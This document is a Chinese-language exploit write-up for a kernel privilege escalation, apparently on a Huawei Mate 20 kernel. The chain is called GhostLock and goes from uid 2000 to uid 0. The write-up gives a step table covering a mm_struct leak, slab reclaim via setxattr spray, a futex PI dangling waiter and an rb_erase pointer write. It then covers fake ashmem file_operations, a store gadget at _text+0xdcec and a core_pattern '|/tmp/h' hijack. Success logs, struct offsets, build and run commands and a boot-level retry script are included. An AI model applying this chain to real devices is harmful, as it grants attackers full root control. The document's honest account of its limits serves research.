# 端到端：uid 2000 → uid 0（已在本机 QEMU 跑通）

> **历史文档（2026-12-12 的 QEMU 旧链：`shrink` + xattr + fake fops + `core_pattern`）。**
> 真机已验证的是 v14 配方（零符号 slide + S2-free `task+0x5F8` 清零 + order-3 AF_UNIX
> 报文 + baseline 后直接 `sched_setattr`，**无** `shrink`/xattr/fops，**无** 间接调用）。
> 当前状态见 [CURRENT-STATE.md](CURRENT-STATE.md) §九，证据见
> [EVIDENCE.md](EVIDENCE.md) §九·三十五（真机 R8 成功）与 §九·三十二（QEMU v8/v14 10/10）。

```
work/logs/gl-r2.log
```

## 结果

```
[gl] gadget=0xffffff954808dcec fake_task=0xffffff954a804000
[gl] page S=0xffffffd437228000 lock=0xffffffd437228060 W=0xffffffd4372280e0 fops=0xffffffd437228220
[gl] ashmem_misc=0xffffff954a6e3bd0 core_pattern=0xffffff954a42eb80
[gl] now uid=2000 euid=2000
[gl] W LOCK_PI(inner)=0 e=0
[gl] O LOCK_PI(target)=0 e=0
[gl] CMP_REQUEUE_PI=-1 errno=35 (Resource deadlock avoided)
[gl] W WAIT_REQUEUE_PI=-1 e=110
[gl] carrier landed on tid 3656; triggering walk
[gl] sched_setattr(tid 3656, nice 19)=0 errno=0
[gl] write stage rc=0
[gl] /dev/ashmem fd=79 (f_op is ours if the write landed)
[gl] core_pattern <- '|/tmp/h h' (9 bytes)
[gl] ioctl(0x6d742f7c, 0xffffff954a42eb80) -> 728511488 errno=0
[gl] ioctl(0x20682f70, 0xffffff954a42eb84) -> 728511488 errno=0
[gl] ioctl(0x68, 0xffffff954a42eb88) -> 728511488 errno=0
[gl] core_pattern now = '|/tmp/h h
[gl] victim status=139 sig=11
[gl] RESULT: kernel ran the helper as uid 0
MARK_CORE_RAN uid=0 euid=0
CapEff:	0000007fffffffff
Uid:	0	0	0	0
[gl] RESULT: uid 2000 -> uid 0 via GhostLock + core_pattern
```

- `Uid: 0 0 0 0`、`CapEff: 0000007fffffffff` —— 内核以 **uid 0、全 capability**
  执行了我们放在 `/tmp/h` 的程序。
- 全程 **零** `kernel BUG` / `Unable to handle` / `Internal error`
  （日志里 3 处 "panic" 字样分别是 bootfail 注册、`hisi_bl31_panic_init`
  和命令行里的 `panic=1`）。
- 这一跑用的是**默认 cmdline**（没有 `nokaslr`），KASLR 是开着的，
  所有地址都来自 `/proc/kallsyms` 的运行时值。

## 整条链

| # | 步骤 | 实现 | 证据 |
|---|---|---|---|
| 1 | KernelSnitch 泄漏 `mm_struct` | `tools/ksnitch.c`（就地内联进 `ghostlock.c`） | `[ks] MM_LEAKED=0xffffffd43722b100` |
| 2 | 释放该 mm，`shrink` 丢弃其 order-3 slab | `mm_reclaim_probe.c` 的 groom / `shrink` | `mm slabs 13 -> 13 -> 3` |
| 3 | 用 8160 字节 `setxattr` 值重占该页，得到"地址已知 ∩ 内容可控"的 `S` | `xattr_spray` | `RECLAIM_HOLD page=...` |

第 1 步和第 4 步落在同一个地址上，这一点是对得上的：

```
[leak] mm=0xffffffd43722b100 target_page=0xffffffd437228000 state=1
[gl]   page S=0xffffffd437228000 lock=0xffffffd437228060 W=0xffffffd4372280e0 fops=0xffffffd437228220
```

`S = mm & ~0x7fff`，`lock/W/fops = S + 0x20 + 页内偏移`。
也就是说第 4 步布置的那张页，正是第 1 步泄漏出来的那个 `mm_struct`
所在的 order-3 slab 页 —— 这正是整条链要的"地址已知 ∩ 内容可控"。

| 4 | 页内布置 fake `rt_mutex` / fake top waiter / fake `file_operations` | `glstage.c: gl_build_page` | `[gl] page S=... lock=... fops=...` |
| 5 | futex 时序造出悬空 `pi_blocked_on` 并拿到 `-EDEADLK` | `glstage.c: gl_waiter/gl_owner` | `errno=35` |
| 6 | 1288 字节 `ioctl` 载体覆盖该 waiter | `glstage.c: ioctl(0xad01)` | `carrier landed` |
| 7 | `sched_setattr` 触发 walk → `rb_erase` 指针写 | `glstage.c: gl_write` | `write stage rc=0` |
| 8 | `*(&ashmem_misc.fops) = S+0x220` | 同上，`target = ashmem_misc+0x10` | `open /dev/ashmem` 后 ioctl 走我们的函数表 |
| 9 | fake fops 的 `unlocked_ioctl = "str x1,[x2]; ret"` 变成任意 8 字节写 | `GADGET_STORE_OFF 0xdcec` | 3 次 ioctl 全部 `errno=0` |
| 10 | `core_pattern = "|/tmp/h h"` → 触发 core dump → 内核以 uid 0 执行 | `gl_escalate` | `Uid: 0 0 0 0` |

## 写原语的确切语义

`rb_erase` 的单子节点路径（`rb_right = NULL`、`rb_left = T`）：

```
pc = node->__rb_parent_color          <- 我们 stamp 的"写入值"
parent = __rb_parent(pc) = pc & ~3    <- 必须可读，否则缺页
tmp = node->rb_left = T
tmp->__rb_parent_color = pc;          =>  *(T) = pc        ← 主写
__rb_change_child(node, T, parent, root);   =>  *(parent+8 或 +0x10) = T   ← 附带写
```

所以：**值必须是"低两位清零后可读"的内核指针**，目标可以任意。这一跑里
`pc = S+0x220`（指向我们自己的页），附带写落在 `S+0x228`（fake fops 的
`.llseek` 槽）——那里本来是 0，被覆盖也不影响后续只用 `.unlocked_ioctl`。

## 关键常量

| 常量 | 值 | 来源 |
|---|---|---|
| `GL_WAITER_OFF` | `0x380` | **guest 内实测**，见 [EVIDENCE.md](EVIDENCE.md) §九 |
| `GL_LOCK_OFF` / `GL_W_OFF` / `GL_FOPS_OFF` | `0x40` / `0xC0` / `0x200` | 页内布局，地址 `S+0x20+off` |
| `struct simple_xattr` 头部 | `0x20` | tmpfs 的 `setxattr` 分配 `0x20 + size` |
| `miscdevice.fops` | `+0x10` | `pahole -C miscdevice` |
| `file_operations.unlocked_ioctl` | `+0x48` | `pahole -C file_operations` |
| `task_struct.pi_blocked_on` | `0x998` | `pahole` |
| store gadget | `_text + 0xdcec` | 扫 `.text` 找到 `str x1,[x2]; ret`（编码 `41 00 00 f9 c0 03 5f d6`） |
| fake task | `empty_zero_page` | 全零页，`try_to_wake_up()` 读 `state==0` 立刻返回 |

## 怎么复现

```bash
cd /home/fangqiyu/projects/mate20-root
make -C exploit build/ghostlock        # 或见 exploit/Makefile 的 ghostlock 规则
timeout 1000 bash scripts/run-exploit.sh exploit/build/ghostlock gl-r2 960 \
    0xffffffc000000000,0xffffffc080000000
```

一次约 12–15 分钟（TCG）。判据是日志里出现
`RESULT: uid 2000 -> uid 0 via GhostLock + core_pattern`。

## 必须说清楚的三个限制

这一跑证明了"内存破坏 → uid 0"这一段在 uid 2000 下完全成立，
但整条链里有三处依赖了靶场/设备已经具备、而**普通用户拿不到**的东西。
不写清楚就成了夸大：

1. **第 2 步的丢弃杠杆是 root-only。**
   `__kmem_cache_shrink()` 是通过写 `/sys/kernel/slab/mm_struct/shrink`
   （`0200`，仅 root）触发的。uid 2000 打不开这个文件。
   自然路径（`__slab_free` 的 `put_cpu_partial` drain）在本机实测
   不能稳定丢弃目标 slab，这正是当初引入 `shrink` 的原因。
   **所以"groom + 丢页"这半段目前不是无特权操作。**
   exploit 在第 5 步之前 `setresuid(2000)`，因此
   "泄漏 → 写原语 → 提权"这半段是真正无特权的，groom 不是。

2. **`/dev/ashmem` 节点由 root 在降权前创建。**
   设备上这个节点本来就存在（`crw-rw-rw-`）；initramfs 里没有 devtmpfs，
   所以由 exploit 自己 `mknod` + `chmod 0666`。这属于"复刻设备环境"，
   不是提权的一部分。

3. **`/proc/kallsyms` 可读。**
   靶场设了 `kptr_restrict=0`，所以能直接拿到 `ashmem_misc`、`core_pattern`、
   `_text`、`empty_zero_page` 的运行时地址。真机若 `kptr_restrict=1`
   则需要另找 KASLR/符号泄漏（本项目第 27 轮起的 KernelSnitch 与
   `getkerneltextstart()` 路线可用于文本段，数据段符号仍是问题）。

## 成功率与失败模式（四次运行）

| 运行 | 结果 |
|---|---|
| `gl-r1` | 写原语执行、无崩，但停在 `open /dev/ashmem: Permission denied`（`mknod` 被 umask 削成 0644，已修） |
| `gl-r2` | **成功**：`Uid: 0 0 0 0`、`CapEff 0x7fffffffff` |
| `gl-r3` | 回收没抢到 → `raw_spin_trylock` 空转 → `soft lockup`，连续 15 分钟不 panic |
| `gl-r4` | 同上第 1 次失败；第 2 次（带 in-boot 重试）泄漏被污染，**且挂住的 worker 后来 oops 到 panic** |

即 **单次成功率约 1/2 ~ 1/3**，由第 2 步（回收）决定。

### 失败为什么会挂住

`DIAG after shrink` 显示 slab 确实被丢弃了，但那一页**没有被我们的 spray 抢到**，
于是 `fake_lock`（`S+0x60`）落在别人的对象上，`raw_spin_trylock(&lock->wait_lock)`
一直失败，walk 就在

```c
raw_spin_unlock_irq(&task->pi_lock);
cpu_relax();
goto retry;
```

里空转。接下来有两种结局，取决于那页上到底是什么对象：

- 那把锁一直被持有 → **永久 soft lockup**（`gl-r3`：15 分钟内每 ~62s 报一次，从未 panic）；
- 锁后来被释放 → walk 继续往下走，`rb_leftmost` 是 NULL，
  `rt_mutex_top_waiter()` 里的 `w->lock` 变成 `*(0x38)` →
  `Unable to handle kernel NULL pointer dereference at virtual address 00000038`
  → `Kernel panic - not syncing: Fatal exception`（`gl-r4` 的 pid 207）。

### 因此：**in-boot 重试行不通**（试过，已回退）

`gl-r4` 里加了一个简单的父进程 supervisor（worker 打到 walk 前写 `/tmp/stage`，
父进程轮询世界可读的 `/proc/sys/kernel/core_pattern` 判断成功，失败就 fork 新
worker 重来）。结果是：

1. 挂住的 worker 持续占满一个 vCPU，把 KernelSnitch 的时序彻底污染 ——
   第 2 次的 `A: scan nslow=12715`（正常约 1000），侧信道直接失效；
2. 而且那个挂住的 worker 自己会在几分钟后把机器 panic 掉。

所以"同一次 boot 内重试"既救不回来、还会把一次可恢复的失败升级成内核 panic。
**supervisor 已从 `tools/ghostlock.c` 移除**，交付的二进制回到单次尝试。

### 正确的重试形态

**在 boot 级别重试**：用脚本反复启动 QEMU，每次只跑一次尝试，
用 `core_pattern` 是否变成 `|/tmp/h`（宿主机读日志即可）判成败。

```bash
for i in $(seq 1 6); do
  bash scripts/run-exploit.sh exploit/build/ghostlock gl-try$i 1000 \
       0xffffffc000000000,0xffffffc080000000
  grep -q "uid 2000 -> uid 0" work/logs/gl-try$i.log && { echo "成功于第 $i 次"; break; }
done
```

按 1/2 ~ 1/3 的单次成功率，6 次内成功的概率约 82% ~ 91%；
每次约 13 分钟，宿主机侧无需任何特权。

---

## 备注

- 本文源码引用均以 `build/Code_Opensource/kernel/` 为根（见 `../README.md` §一）。
- 限制 ①（root-only 的 `shrink`）的替代方案与当前假设见
  [OPEN-PROBLEMS.md §1](OPEN-PROBLEMS.md) 与 [DEVICE.md](DEVICE.md) §四。
- `KERNEL-FACTS-FROM-EXPERT.md` 已于 2026-12-11 并入
  [EVIDENCE.md](EVIDENCE.md) §四/§十 与 [REFERENCE-TABLE.md](REFERENCE-TABLE.md)；
  它原来的结论（写原语只能写指针、`rt_mutex_top_waiter` 的 `BUG_ON`、
  SLUB 回收是概率事件）现在都在那两份里。
